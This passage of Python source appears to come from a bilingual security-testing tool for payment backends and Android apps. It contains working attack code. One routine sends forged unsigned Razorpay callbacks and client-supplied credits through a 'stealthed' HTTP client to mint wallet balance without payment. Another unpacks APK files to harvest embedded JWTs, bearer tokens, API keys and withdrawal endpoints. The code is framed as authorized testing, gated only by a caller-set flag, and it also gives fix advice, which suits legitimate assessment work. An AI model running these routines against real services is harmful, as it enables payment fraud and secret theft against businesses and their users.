            "PARTIAL_OR_UNVALIDATED_2XX": "PARTIAL — tampered request 2xx, balance unchanged",
            "PROTECTED_REJECTED": "PROTECTED — server ne tampering block ki",
        }[verdict],
        "verdict_label_en": {
            "VULNERABLE_AMOUNT_CREDITED": "VULNERABLE — tampered amount credited to the test ID",
            "PARTIAL_OR_UNVALIDATED_2XX": "PARTIAL — tampered request returned 2xx, balance unchanged",
            "PROTECTED_REJECTED": "PROTECTED — server blocked the tampering attempt",
        }[verdict],
        "headline_hi": ai.get("headline_hi"),
        "headline_en": ai.get("headline_en"),
        "proof_summary_hi": ai.get("proof_summary_hi"),
        "proof_summary_en": ai.get("proof_summary_en"),
        "what_happened_hi": what_happened_hi,
        "what_happened_en": what_happened_en,
        "next_actions": ai.get("next_actions") or fallback_proof["next_actions"],
        "engine": ai.get("engine"),
        "confidence_note": ai.get("confidence_note"),
        "server_fix": fix_text,
        "payload_fields_changed": amount_fields_changed,
        "payload_keys": sorted(str(k) for k in payload.keys())[:30],
        "tampered_request": {
            "method": method,
            "url": target_url,
            "status": main_status,
            "body_preview": main_body,
            "error": main_error,
            "confirms_tampered_amount": confirms,
            "static_html_endpoint": main_static_html,
            "classification": (
                "STATIC_HTML_ENDPOINT / NO_JSON_MUTATION"
                if main_static_html
                else ""
            ),
        },
        "before_read": before_result,
        "after_read": after_result,
        "final_read": final_result,
        "balance_attempts": before_attempts + after_attempts,
        "unauth_check": {
            "method": method,
            "url": target_url,
            "status": unauth_status,
            "accepted_without_auth": unauth_accepted,
            "body_preview": unauth_body,
        },
        "replay_check": {
            "status": replay_status,
            "accepted": replay_accepted,
            "guard_present": replay_guard_present,
            "credited_again": replay_credited,
            "balance_after_replay": replay_after,
            "skipped_due_to_credit": replay_skipped,
            "body_preview": replay_body,
        },
        "idor_check": {
            "applicable": idor_applicable,
            "status": idor_status,
            "accepted_dummy_user": idor_accepted,
            "body_preview": idor_body,
        },
        "findings": findings,
        "safety": {
            "authorized_test_account_required": True,
            "public_target_only": True,
            "raw_token_stored": False,
            "read_methods_for_balance": ["GET"],
            "mutation_methods_allowed": sorted(SAFE_METHODS),
            "note": "Client-approved test account only. No production user account is targeted.",
        },
    }


# ---------------------------------------------------------------------------
# v6.3.0 add-on - Zero-Payment (Rs.0 -> Rs.500) authorized tamper proof
# ---------------------------------------------------------------------------
ZERO_PAYMENT_VERDICT_LABELS = {
    "VULNERABLE_ZERO_PAYMENT_CREDIT": (
        "VULNERABLE — bina payment ke test wallet credit ho gaya (Rs.0 -> Rs.500)",
        "VULNERABLE — test wallet credited with ZERO payment (Rs.0 -> Rs.500)",
    ),
    "SERVER_PROTECTED_CLIENT_EXPOSED": (
        "SERVER PROTECTED / CLIENT EXPOSED — server ne block kiya, lekin app side amount trust karta hai",
        "SERVER PROTECTED / CLIENT EXPOSED — server blocked it, but the app still trusts client amounts",
    ),
    "PROTECTED": (
        "PROTECTED — server ne zero-payment tamper reject kiya",
        "PROTECTED — server rejected the zero-payment tamper",
    ),
    "PARTIAL_OR_UNVALIDATED_2XX": (
        "PARTIAL — tampered zero-payment request 2xx, balance unchanged",
        "PARTIAL — tampered zero-payment request returned 2xx, balance unchanged",
    ),
    "TRANSPORT_BLOCKED": (
        "TRANSPORT BLOCKED — request target tak nahi pahunchi",
        "TRANSPORT BLOCKED — the request never reached the target",
    ),
}
ZERO_PAYMENT_VARIANTS = (
    (
        "client_supplied_credit",
        "Client-supplied wallet credit (amount=500, wallet_credit=500, payment_status=success)",
    ),
    (
        "forged_razorpay_callback",
        "Forged unsigned Razorpay callback (razorpay_signature=forged_sig, amount=500)",
    ),
    (
        "amount_downgrade",
        "Amount downgrade (amount=1, expected_amount=500) with zero payment",
    ),
)
ZERO_PAYMENT_PROOF_FIELDS = (
    "amount",
    "order_amount",
    "wallet_credit",
    "credit",
    "coins",
    "payment_status",
    "expected_amount",
    "razorpay_payment_id",
    "razorpay_signature",
    "razorpay_order_id",
    "currency",
)


def _zero_payment_payload(variant: str, tampered_amount: float, sample: dict | None = None) -> dict:
    amount = int(tampered_amount) if float(tampered_amount).is_integer() else tampered_amount
    base = copy.deepcopy(sample) if isinstance(sample, dict) and sample else {}
    if variant == "client_supplied_credit":
        return {
            **base,
            "amount": amount,
            "order_amount": amount,
            "wallet_credit": amount,
            "credit": amount,
            "currency": "INR",
            "payment_status": "success",
            "payment_id": "pay_test_zero_payment",
        }
    if variant == "forged_razorpay_callback":
        return {
            **base,
            "razorpay_payment_id": "pay_test_tamper",
            "razorpay_signature": "forged_sig",
            "razorpay_order_id": "order_test_tamper",
            "amount": amount,
            "currency": "INR",
            "status": "captured",
        }
    return {
        **base,
        "amount": 1,
        "expected_amount": amount,
        "order_amount": amount,
        "currency": "INR",
        "payment_status": "success",
    }


def _zero_payment_verdict_text(
    verdict: str,
    before,
    after,
    diff,
    tampered_amount,
    last_status: int,
) -> tuple[str, str, str, str]:
    """Bilingual headline + proof summary for the zero-payment tamper proof."""
    pair_before = "Rs.0" if before is None else f"Rs.{before:g}" if isinstance(before, (int, float)) else str(before)
    pair_after = "--" if after is None else f"Rs.{after:g}" if isinstance(after, (int, float)) else str(after)
    diff_text = "--" if diff is None else f"Rs.{diff:g}"
    tampered = f"Rs.{tampered_amount:g}" if isinstance(tampered_amount, (int, float)) else str(tampered_amount)
    if verdict == "VULNERABLE_ZERO_PAYMENT_CREDIT":
        headline_en = (
            f"Proof: Balance changed from {pair_before} to {pair_after} with ZERO payment — "
            "server trusts client-supplied amount"
        )
        headline_hi = (
            f"Proof: Balance {pair_before} se {pair_after} ho gaya, ek rupaya payment kiye bina — "
            "server client-supplied amount par bharosa kar raha hai"
        )
        proof_en = (
            f"Authorized test-ID flow: before balance {pair_before}. A tampered credit/order request of "
            f"{tampered} was sent with Rs.0 paid (no gateway payment, forged unsigned callback). The server "
            f"accepted it (HTTP {last_status}) and the after balance became {pair_after} "
            f"(exact diff {diff_text}). This is a zero-payment wallet credit — an attacker can mint balance "
            "without paying."
        )
        proof_hi = (
            f"Authorized test-ID flow: before balance {pair_before}. {tampered} ka tampered credit/order "
            f"request bheja gaya jisme Rs.0 pay hua (gateway payment nahi, forged unsigned callback). "
            f"Server ne accept kar liya (HTTP {last_status}) aur after balance {pair_after} ho gaya "
            f"(exact diff {diff_text}). Yeh zero-payment wallet credit hai — attacker bina payment ke "
            "balance bana sakta hai."
        )
        fix = (
            "Credit wallets only from a server-verified payment ledger (signed webhook + order id); "
            "never trust client amount/order_amount/wallet_credit fields."
        )
    elif verdict == "SERVER_PROTECTED_CLIENT_EXPOSED":
        headline_en = (
            f"Server blocked the zero-payment {tampered} credit (HTTP {last_status}); "
            "client still builds amounts server-side-unsafe"
        )
        headline_hi = (
            f"Server ne zero-payment {tampered} credit block kiya (HTTP {last_status}); "
            "lekin client app amount ko trust karta hai"
        )
        proof_en = (
            f"Before balance {pair_before}; the zero-payment {tampered} request was rejected "
            f"(HTTP {last_status}) and the after balance stayed {pair_after} (diff {diff_text}). "
            "The backend is protected, but the shipped app lacks SSL pinning / exports the payment "
            "activity / has an open WebView JS interface, so a rooted-device attacker can still intercept "
            "and replay tampered amounts."
        )
        proof_hi = (
            f"Before balance {pair_before}; zero-payment {tampered} request reject hui "
            f"(HTTP {last_status}) aur after balance {pair_after} hi raha (diff {diff_text}). "
            "Backend protected hai, lekin shipped app me SSL pinning nahi hai / payment activity exported "
            "hai / WebView JS interface khula hai, isliye rooted-device attacker tampered amount intercept "
            "aur replay kar sakta hai."
        )
        fix = (
            "Keep the server-side ledger validation and add SSL pinning, remove exported payment "
            "activities and close WebView JS bridges."
        )
    elif verdict == "PARTIAL_OR_UNVALIDATED_2XX":
        headline_en = (
            f"Zero-payment {tampered} request returned HTTP {last_status} but balance stayed {pair_after}"
        )
        headline_hi = (
            f"Zero-payment {tampered} request par HTTP {last_status} mila, lekin balance {pair_after} hi raha"
        )
        proof_en = (
            f"Before balance {pair_before}; the zero-payment {tampered} request returned 2xx without "
            f"rejection, and the after balance stayed {pair_after} (diff {diff_text}). A later payment "
            "callback could still credit the tampered amount."
        )
        proof_hi = (
            f"Before balance {pair_before}; zero-payment {tampered} request 2xx mili bina reject hue, "
            f"aur after balance {pair_after} hi raha (diff {diff_text}). Baad me payment callback galat "
            "amount credit kar sakta hai."
        )
        fix = "Reject client-supplied amounts before returning 2xx and reconcile credits from the gateway ledger."
    elif verdict == "TRANSPORT_BLOCKED":
        headline_en = "Zero-payment tamper could not reach the target (transport blocked)"
        headline_hi = "Zero-payment tamper target tak nahi pahuncha (transport blocked)"
        proof_en = "The authorized zero-payment probe failed at the transport layer; no balance change was observed."
        proof_hi = "Authorized zero-payment probe transport layer par fail hui; koi balance change observe nahi hua."
        fix = "Re-run the proof from a network path that can reach the backend."
    else:
        headline_en = (
            f"Server rejected the zero-payment {tampered} tamper (HTTP {last_status}); test ID protected"
        )
        headline_hi = (
            f"Server ne zero-payment {tampered} tamper reject kiya (HTTP {last_status}); test ID protected hai"
        )
        proof_en = (
            f"Before balance {pair_before}; every zero-payment tamper variant of {tampered} was rejected "
            f"(last HTTP {last_status}) and the after balance stayed {pair_after} (diff {diff_text}). "
            "Server-side amount validation is working."
        )
        proof_hi = (
            f"Before balance {pair_before}; {tampered} ke saare zero-payment tamper variants reject hue "
            f"(last HTTP {last_status}) aur after balance {pair_after} hi raha (diff {diff_text}). "
            "Server-side amount validation kaam kar rahi hai."
        )
        fix = "Keep server-side amount validation and add an explicit zero-payment regression test in CI."
    return headline_en[:360], headline_hi[:360], proof_en[:1400], proof_hi[:1400]


async def run_zero_payment_tamper_proof(
    target_url: str,
    balance_check_url: str = "",
    auth_token: str = "",
    method: str = "POST",
    tampered_amount: float = 500,
    original_amount: float = 0,
    sample_payload: dict | None = None,
    authorized_test_account: bool = False,
    client_exposure: dict | None = None,
) -> dict:
    """Authorized Rs.0 -> Rs.500 zero-payment wallet/order tamper proof.

    Reads before balance, sends three zero-payment tampered variants (client
    credit, forged Razorpay callback, amount downgrade), re-reads the balance
    and returns the exact before -> after diff. Stops after the first proven
    credit so the client's test wallet is never credited twice.
    """
    if authorized_test_account is not True:
        raise ValueError("Explicit authorized_test_account=True confirmation is required")
    if not target_url or not str(target_url).strip():
        raise ValueError("target_url is required")

    method = (method or "POST").upper().strip()
    if method not in SAFE_METHODS:
        raise ValueError("method must be POST, PUT or PATCH for a zero-payment proof")

    target_url = _flexible_url(target_url)
    if balance_check_url:
        balance_check_url = _flexible_url(balance_check_url)
    for label, candidate in (("target_url", target_url), ("balance_check_url", balance_check_url)):
        if not candidate:
            continue
        allowed, _resolved, reason = is_public_target(candidate)
        if not allowed:
            raise ValueError(f"{label} blocked: {reason}")

    try:
        tampered_amount = float(tampered_amount)
        original_amount = float(original_amount)
    except Exception:
        raise ValueError("tampered_amount must be numeric")
    if tampered_amount <= 0 or tampered_amount > 1_000_000:
        raise ValueError("tampered_amount must be positive and below 1,000,000")

    exposure = dict(client_exposure or {})
    exposure_signals = [
        key
        for key in (
            "ssl_pinning_missing",
            "razorpay_activity_exported",
            "webview_js_interface_open",
            "client_amount_trusted",
        )
        if exposure.get(key)
    ]

    timeout = httpx.Timeout(28.0, connect=10.0)
    variants: list[dict] = []
    credited = False
    before_balance = None
    after_balance = None
    diff_balance = None
    last_status = 0
    skip_reason = ""
    async with create_stealthed_async_client(timeout=timeout, follow_redirects=False) as client:
        before_result, before_attempts = await _read_balance(
            client, target_url, balance_check_url, auth_token
        )
        before_balance = before_result.get("balance")
        resolved_balance_url = before_result.get("url") or balance_check_url
        for variant, label in ZERO_PAYMENT_VARIANTS:
            if credited:
                variants.append(
                    {
                        "variant": variant,
                        "label": label,
                        "status": -1,
                        "accepted": False,
                        "skipped": True,
                        "reason": skip_reason or "already credited; extra credit avoided",
                    }
                )
                continue
            payload = _zero_payment_payload(variant, tampered_amount, sample_payload)
            entry: dict = {
                "variant": variant,
                "label": label,
                "payload_keys": sorted(str(k) for k in payload.keys())[:20],
                "amount_paid": 0,
                "tampered_amount": tampered_amount,
            }
            try:
                resp = await client.request(
                    method,
                    target_url,
                    headers=_headers(auth_token, authorized=True),
                    json=payload,
                )
                entry["status"] = resp.status_code
                last_status = resp.status_code
                entry["static_html_endpoint"] = _is_static_html_without_mutation(resp)
                entry["accepted"] = 200 <= resp.status_code < 300
                entry["confirms_tampered_amount"] = (
                    False
                    if entry["static_html_endpoint"]
                    else _confirms_tampered_amount(resp, tampered_amount)
                )
                entry["body_preview"] = _redact_text(resp.text, 300)
            except Exception as exc:
                entry["status"] = 0
                entry["accepted"] = False
                entry["error"] = type(exc).__name__
            read_result, _attempts = await _read_balance(
                client, target_url, resolved_balance_url, auth_token
            )
            if not resolved_balance_url and read_result.get("url"):
                resolved_balance_url = str(read_result.get("url") or "")
            entry["balance_after"] = read_result.get("balance")
            if (
                entry["balance_after"] is not None
                and before_balance is not None
            ):
                entry["balance_diff"] = entry["balance_after"] - before_balance
            if (
                entry.get("balance_diff") is not None
                and entry["balance_diff"] >= max(1.0, tampered_amount * 0.5)
            ) or (
                entry.get("accepted")
                and entry.get("confirms_tampered_amount")
                and not entry.get("static_html_endpoint")
            ):
                entry["credited"] = True
                credited = True
                after_balance = entry.get("balance_after")
                diff_balance = entry.get("balance_diff")
                skip_reason = "zero-payment credit already proven; extra credit avoided"
            variants.append(entry)
            if credited:
                break
        final_result, _final_attempts = await _read_balance(
            client, target_url, resolved_balance_url, auth_token
        )
        final_balance = final_result.get("balance")

    if after_balance is None:
        after_balance = final_balance
    if diff_balance is None and before_balance is not None and after_balance is not None:
        diff_balance = after_balance - before_balance

    statuses = [v.get("status") for v in variants if not v.get("skipped")]
    accepted_any = any(v.get("accepted") for v in variants)
    all_rejected = bool(statuses) and all(
        isinstance(st, int) and st in (400, 401, 403, 405, 409, 422, 429) for st in statuses
    )
    transport_blocked = bool(statuses) and all(
        not isinstance(st, int) or st == 0 for st in statuses
    )

    if credited:
        verdict = "VULNERABLE_ZERO_PAYMENT_CREDIT"
    elif all_rejected and (diff_balance is None or diff_balance <= 0):
        verdict = "SERVER_PROTECTED_CLIENT_EXPOSED" if exposure_signals else "PROTECTED"
    elif accepted_any and (diff_balance is None or diff_balance <= 0):
        verdict = "PARTIAL_OR_UNVALIDATED_2XX"
    elif transport_blocked:
        verdict = "TRANSPORT_BLOCKED"
    else:
        verdict = "PROTECTED"

    headline_en, headline_hi, proof_en, proof_hi = _zero_payment_verdict_text(
        verdict, before_balance, after_balance, diff_balance, tampered_amount, last_status
    )
    label_hi, label_en = ZERO_PAYMENT_VERDICT_LABELS[verdict]

    findings: list[dict] = []
    if verdict == "VULNERABLE_ZERO_PAYMENT_CREDIT":
        findings.append(
            _finding(
                "CRITICAL: Zero-Payment Wallet Credit (Rs.0 -> Rs.500) Accepted",
                "CRITICAL: Zero-payment wallet credit (Rs.0 -> Rs.500) accept hua",
                "Critical",
                target_url,
                f"Before={before_balance}, zero payment, tampered={tampered_amount:g}, "
                f"after={after_balance}, diff={diff_balance}",
                "A client-supplied credit/order request with zero payment increased the test wallet balance. "
                "An attacker can mint balance without paying.",
                "Bina payment ke client-supplied credit/order request se test wallet balance badh gaya. "
                "Attacker free balance bana sakta hai.",
                "Credit wallets only from a server-verified payment ledger (signed webhook + order id).",
                category="FinTech & Business Logic",
            )
        )
    elif verdict == "SERVER_PROTECTED_CLIENT_EXPOSED":
        findings.append(
            _finding(
                "Server Protected / Client Exposed: Zero-Payment Tamper Blocked",
                "Server Protected / Client Exposed: zero-payment tamper block hua",
                "Medium",
                target_url,
                f"All zero-payment variants rejected; exposed signals: {', '.join(exposure_signals)}",
                "The backend rejected every zero-payment variant, but the shipped app still trusts "
                "client-side amounts or exposes interceptable payment components.",
                "Backend ne saare zero-payment variants reject kiye, lekin shipped app client-side amount "
                "trust karta hai ya interceptable payment components expose karta hai.",
                "Keep server validation and harden the app: SSL pinning, no exported payment screens, "
                "closed WebView JS bridges.",
                category="FinTech & Business Logic",
            )
        )
    elif verdict == "PROTECTED":
        findings.append(
            _finding(
                "Zero-Payment Tamper Rejected (Test ID Protected)",
                "Zero-payment tamper reject hua (test ID protected)",
                "Info",
                target_url,
                f"All zero-payment variants rejected; before={before_balance}, after={after_balance}",
                "Every zero-payment credit/order variant was rejected and the balance stayed unchanged.",
                "Saare zero-payment credit/order variants reject hue aur balance unchanged raha.",
                "Keep server-side amount validation and add a zero-payment regression test in CI.",
                confidence="VERIFIED PROTECTED (100%)",
                category="FinTech & Business Logic",
            )
        )

    return {
        "ok": True,
        "engine": "zero-payment-tamper-proof-v6.3.0",
        "authorized_test_account": True,
        "target_url": target_url,
        "balance_check_url": before_result.get("url") or balance_check_url,
        "method": method,
        "original_amount": original_amount,
        "tampered_amount": tampered_amount,
        "amount_paid": 0,
        "token_masked": mask_token(auth_token),
        "before_balance": before_balance,
        "after_balance": after_balance,
        "final_balance": final_balance,
        "diff_balance": diff_balance,
        "balance_diff": diff_balance,
        "verdict": verdict,
        "verdict_label_en": label_en,
        "verdict_label_hi": label_hi,
        "headline_en": headline_en,
        "headline_hi": headline_hi,
        "proof_summary_en": proof_en,
        "proof_summary_hi": proof_hi,
        "proof_block_en": (
            f"Before Balance: {before_balance if before_balance is not None else '--'}  ->  "
            f"Tampered Request: Rs.{tampered_amount:g} (Rs.0 paid)  ->  "
            f"After Balance: {after_balance if after_balance is not None else '--'}  ->  "
            f"Exact Diff: {diff_balance if diff_balance is not None else '--'}"
        ),
        "proof_block_hi": (
            f"Before Balance: {before_balance if before_balance is not None else '--'}  ->  "
            f"Tampered Request: Rs.{tampered_amount:g} (Rs.0 paid)  ->  "
            f"After Balance: {after_balance if after_balance is not None else '--'}  ->  "
            f"Exact Diff: {diff_balance if diff_balance is not None else '--'}"
        ),
        "variants": variants,
        "balance_attempts": before_attempts,
        "client_exposure": {
            "signals": exposure_signals,
            "details": exposure,
        },
        "next_actions": [
            "Credit wallets only from a server-verified payment ledger (signed webhook + order id).",
            "Reject client-supplied amount, order_amount and wallet_credit fields.",
            "Verify Razorpay/Stripe signature server-side before any credit.",
            "Use idempotency keys and amount checks derived from the gateway order.",
            "Add a CI regression test for zero-payment credit requests.",
        ],
        "findings": findings,
        "safety": {
            "authorized_test_account_required": True,
            "public_target_only": True,
            "amount_paid": 0,
            "raw_token_stored": False,
            "non_destructive": False,
            "note": "Client-approved test account only, zero real payment, single credit proof then stop.",
        },
    }



# ---------------------------------------------------------------------------
# v4.9.0 add-on - built-in APK surface extraction + token tamper proof
# ---------------------------------------------------------------------------
TEXT_MEMBER_EXTS = (
    ".dex",
    ".so",
    ".xml",
    ".json",
    ".txt",
    ".js",
    ".dart",
    ".properties",
    ".env",
    ".yaml",
    ".yml",
    ".kt",
    ".java",
    ".smali",
)
APK_URL_RE = re.compile(
    r"https?://[a-zA-Z0-9.-]+(?::\d{2,5})?(?:/[A-Za-z0-9._/?=&%{}-]*)?"
)
APK_ROUTE_RE = re.compile(
    r"(?<![\w.])/(?:api(?:/v\d+)?/)?(?:[A-Za-z0-9_-]+/)*"
    r"(?:wallet|withdraw|withdrawal|balance|deposit|claim|bonus|login|auth|otp|payment|"
    r"payout|order|game|result|profile|credit)(?:/[A-Za-z0-9_-]+)*",
    re.IGNORECASE,
)
JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{0,}")
BEARER_TOKEN_RE = re.compile(r"(?i)bearer\s+([A-Za-z0-9._~+/-]{16,}=*)")
TOKEN_ASSIGN_RE = re.compile(
    r"(?i)(?:api[_-]?key|access[_-]?token|auth[_-]?token|id[_-]?token|token|secret)"
    r"\s*[:=]\s*[\"']([A-Za-z0-9._~+/-]{16,200})[\"']"
)
TOKEN_PLACEHOLDER_HINTS = (
    "your_",
    "your-",
    "example",
    "placeholder",
    "sample",
    "dummy",
    "xxxx",
    "insert_",
    "changeme",
    "todo",
    "test_token",
    "secret_key",
    "flutter",
    "dart:",
    "package:",
    "androidx",
    "kotlin",
    "com.google",
    "firebase",
    "googleapis",
    "gstatic",
    "schema",
    "w3.org",
)
MUTATION_HINTS = (
    "withdraw",
    "withdrawal",
    "payout",
    "deposit",
    "credit",
    "claim",
    "bonus",
    "payment",
    "order",
    "wallet",
)
BALANCE_HINTS = ("balance", "wallet", "profile")
KNOWN_TLDS = {
    "com", "net", "org", "io", "app", "dev", "in", "co", "ai", "xyz", "pro", "shop",
    "online", "site", "tech", "cloud", "me", "us", "uk", "de", "info", "biz", "tv",
    "live", "fun", "games", "bet", "win", "vip", "club", "store", "link", "one", "run",
    "money", "pay", "finance", "bank", "exchange", "capital", "credit", "loan",
    "insurance", "legal", "consulting", "security", "email", "chat", "social",
    "download", "stream", "video", "music", "art", "design", "studio", "travel",
    "health", "care", "education", "jobs", "team", "group", "global", "company",
    "business", "market", "trade", "invest", "fund", "wealth", "asset", "property",
    "rent", "energy", "city", "community", "foundation", "church", "love", "date",
    "family", "pet", "dog", "game", "gaming", "sport", "fitness", "coach", "wiki",
    "blog", "forum", "support", "help", "guide", "review", "deal", "sale", "gift",
    "toy", "fashion", "beauty", "jewelry", "watch", "shoes", "delivery", "express",
    "taxi", "car", "bike", "tours", "flights", "tickets", "events", "party", "film",
    "movie", "cinema", "show", "radio", "podcast", "magazine", "daily", "times",
    "today", "now", "fast", "quick", "smart", "best", "plus", "extra", "ultra",
    "mega", "super", "meta", "neo", "new", "go", "get", "buy", "sell", "send",
    "give", "make", "build", "create", "open", "free", "easy", "simple", "clean",
    "safe", "secure", "trust", "verified", "official", "real", "true", "genuine",
    "quality", "premium", "luxury", "elite", "prime", "top",
}
PLACEHOLDER_HOST_HINTS = (
    "client-site", "target-webapp", "yourdomain", "your-domain", "example",
    "localhost", "acme", "company.com", "site.com", "website.com",
)


def _plausible_host(host: str) -> bool:
    h = (host or "").lower().rstrip(".")
    if not h or "." not in h:
        return False
    if h.rsplit(".", 1)[-1] not in KNOWN_TLDS:
        return False
    return True


def _host_placeholder_penalty(host: str) -> int:
    h = (host or "").lower()
    if any(hint in h for hint in PLACEHOLDER_HOST_HINTS):
        return 10
    labels = h.split(".")
    if any(label in ("client", "target", "example", "test", "sample", "dummy", "yourdomain") for label in labels):
        return 5
    return 0


def _is_local_host(host: str) -> bool:
    h = (host or "").lower()
    if h in ("localhost", "127.0.0.1", "0.0.0.0", "::1"):
        return True
    if h.startswith("192.168.") or h.startswith("10."):
        return True
    return bool(re.match(r"^172\.(1[6-9]|2\d|3[01])\.", h))


def _prefer_https_url(url: str) -> str:
    """Upgrade http:// to https:// except for local/private test hosts."""
    text = (url or "").strip()
    if not text.lower().startswith("http://"):
        return text
    try:
        host = (urlparse(text).hostname or "").lower()
    except Exception:
        return text
    if _is_local_host(host):
        return text
    return "https://" + text[len("http://"):]


def _shannon_entropy(value: str) -> float:
    if not value:
        return 0.0
    freq: dict[str, int] = {}
    for ch in value:
        freq[ch] = freq.get(ch, 0) + 1
    total = len(value)
    return -sum((c / total) * __import__("math").log2(c / total) for c in freq.values())


def _apk_strings(apk_bytes: bytes, max_total: int = 12_000_000) -> str:
    """Extract printable strings from DEX/.so and text members of an APK."""
    chunks: list[str] = []
    total = 0
    try:
        zf = zipfile.ZipFile(io.BytesIO(apk_bytes))
    except Exception:
        return ""
    with zf:
        for info in zf.infolist():
            if info.file_size <= 0 or info.file_size > 8_000_000:
                continue
            name = info.filename.lower()
            if not name.endswith(TEXT_MEMBER_EXTS):
                continue
            try:
                data = zf.read(info)[:4_000_000]
            except Exception:
                continue
            if name.endswith((".dex", ".so")):
                runs = re.findall(rb"[ -~]{6,300}", data)
                text = "\n".join(r.decode("ascii", errors="ignore") for r in runs)
            else:
                text = data.decode("utf-8", errors="ignore")
            chunks.append(text)
            total += len(text)
            if total >= max_total:
                break
    return "\n".join(chunks)[:max_total]


def _jwt_shape(token: str) -> bool:
    parts = (token or "").split(".")
    if len(parts) != 3:
        return False
    header = _decode_jwt_part(parts[0])
    payload = _decode_jwt_part(parts[1])
    return bool(header and payload and header.get("alg") is not None)


def _decode_jwt_part(part: str) -> dict:
    try:
        pad = "=" * (-len(part) % 4)
        raw = base64.urlsafe_b64decode(part + pad)
        obj = json.loads(raw.decode("utf-8", errors="ignore"))
        return obj if isinstance(obj, dict) else {}
    except Exception:
        return {}


def _plausible_token(raw: str) -> bool:
    token = (raw or "").strip().strip("\"'")
    if not (14 <= len(token) <= 400):
        return False
    low = token.lower()
    if any(hint in low for hint in TOKEN_PLACEHOLDER_HINTS):
        return False
    if low.startswith(("http://", "https://", "bearer ")):
        return False
    if re.fullmatch(r"[\d.]+", token):
        return False
    if low.startswith(("rzp_live_", "rzp_test_", "sk_live_")):
        if not re.search(r"\d", token.split("_", 2)[-1]):
            return False
    if _jwt_shape(token):
        return True
    has_digit = bool(re.search(r"\d", token))
    if not has_digit:
        # Non-JWT identifiers without a digit are almost always SDK symbols.
        return False
    return _shannon_entropy(token) >= 3.0


# v6.3.0 - third-party SDK / telemetry / Java bytecode symbol noise.
SDK_NOISE_SUFFIXES = (
    "psb.dev",
    "aomedia.org",
    "slf4j.org",
    "mxpnl.com",
    "mixpanel.com",
    "google.com",
    "googleapis.com",
    "gstatic.com",
    "firebaseio.com",
    "crashlytics.com",
    "razorpay.com",
    "apache.org",
    "w3.org",
    "xmlpull.org",
    "schemas.android.com",
)
JAVA_METHOD_RE = re.compile(r"^[a-z][a-zA-Z0-9$]*[A-Z][a-zA-Z0-9$]*$")
JAVA_CONSTANT_RE = re.compile(r"^[A-Z][A-Z0-9_]{2,}$")
STATIC_ASSET_EXTS = (".json", ".js", ".css", ".png", ".jpg", ".jpeg", ".gif", ".svg", ".xml", ".html")


def _is_sdk_noise_host(host: str) -> bool:
    h = (host or "").lower().rstrip(".")
    if not h:
        return False
    return any(h == suffix or h.endswith("." + suffix) for suffix in SDK_NOISE_SUFFIXES)


def _is_java_symbol_route(route: str) -> bool:
    """True for single-segment Java method / constant names extracted from DEX."""
    raw = (route or "").strip().strip("\"'")
    if not raw:
        return False
    if raw.startswith(("http://", "https://")):
        raw = urlparse(raw).path or ""
    segments = [seg for seg in raw.split("/") if seg]
    if len(segments) != 1:
        return False
    seg = segments[0].split("?")[0].split("#")[0]
    if not seg or seg.lower().endswith(STATIC_ASSET_EXTS):
        return False
    return bool(JAVA_METHOD_RE.match(seg) or JAVA_CONSTANT_RE.match(seg))


def sanitize_discovered_endpoints(
    endpoints: list | None,
    target_base_url: str = "",
) -> list[str]:
    """Drop SDK/telemetry hosts and Java bytecode symbols from discovered routes.

    A URL whose host matches the explicit authorized `target_base_url` host is
    always kept, even if it looks like an SDK domain (client may target it).
    """
    target_host = (urlparse(_flexible_url(target_base_url)).hostname or "").lower() if target_base_url else ""
    out: list[str] = []
    seen: set[str] = set()
    for item in endpoints or []:
        raw = item if isinstance(item, str) else ""
        if isinstance(item, dict):
            raw = str(
                item.get("url")
                or item.get("endpoint")
                or item.get("path")
                or item.get("route")
                or ""
            )
        url = (raw or "").strip()
        if not url:
            continue
        if url.startswith(("http://", "https://")):
            host = (urlparse(url).hostname or "").lower()
            if host != target_host and _is_sdk_noise_host(host):
                continue
            if _is_java_symbol_route(url):
                continue
            key = url
        else:
            if _is_java_symbol_route(url):
                continue
            key = url
        if key in seen:
            continue
        seen.add(key)
        out.append(url)
    return out


def _clean_route(route: str) -> str:
    text = (route or "").strip().strip("\"'")
    text = re.split(r"[\s\"'<>\\]", text)[0]
    text = text.rstrip(".,;:)")
    if not text or len(text) > 140:
        return ""
    low = text.lower()
    if low.startswith(("/data/", "/system/", "/proc/", "/sdcard/", "/storage/", "/vendor/", "/mnt/")):
        return ""
    if any(ch in text for ch in ("{", "}", "%", "$")):
        return ""
    if _is_java_symbol_route(text):
        return ""
    return text


def _rank_endpoint(url: str) -> int:
    low = (url or "").lower()
    if any(seg in low for seg in ("withdraw", "payout", "deposit", "credit", "claim", "bonus")):
        return 0
    if any(seg in low for seg in ("wallet", "balance")):
        return 1
    if any(seg in low for seg in ("login", "auth", "otp")):
        return 2
    return 3


def _apk_client_exposure(text: str) -> dict:
    """v6.3.0 - flag app-side payment weaknesses from APK string evidence."""
    low = (text or "").lower()
    pin_hints = (
        "certificatepinner",
        "sslpin",
        "ssl_pinning",
        "sslpinning",
        "network_security_config",
        "trustkit",
        "okhttp3.certificatepinner",
    )
    return {
        "ssl_pinning_missing": not any(hint in low for hint in pin_hints),
        "razorpay_activity_exported": "razorpaypaymentactivity" in low,
        "webview_js_interface_open": "addjavascriptinterface" in low,
    }


def _extract_apk_surface_raw(apk_bytes: bytes, filename: str = "") -> dict:
    """Best-effort API surface + embedded token extraction. Raw tokens stay internal."""
    text = _apk_strings(apk_bytes)
    urls: list[str] = []
    for match in APK_URL_RE.findall(text):
        clean = match.rstrip(".,;:)")
        if clean and clean not in urls:
            urls.append(clean)
        if len(urls) >= 300:
            break

    routes: list[str] = []
    for match in APK_ROUTE_RE.findall(text):
        clean = _clean_route(match)
        if clean and clean not in routes:
            routes.append(clean)
        if len(routes) >= 60:
            break

    origin_entries = extract_backend_origins(urls, limit=3)
    origins = [
        _prefer_https_url(entry["origin"])
        for entry in origin_entries
        if _plausible_host(urlparse(entry["origin"]).hostname or "")
        and not _is_noise_host(urlparse(entry["origin"]).hostname or "")
    ]

    def _url_allowed(url: str) -> bool:
        host = (urlparse(url).hostname or "").lower().rstrip(".")
        if not _plausible_host(host):
            return False
        if _is_sdk_noise_host(host):
            return False
        return not any(
            host == suffix or host.endswith("." + suffix)
            for suffix in AUTO_EXTRACT_IGNORE_SUFFIXES
        )

    endpoints: list[str] = []
    for origin in origins:
        for route in routes:
            candidate = origin + route
            if candidate not in endpoints:
                endpoints.append(candidate)
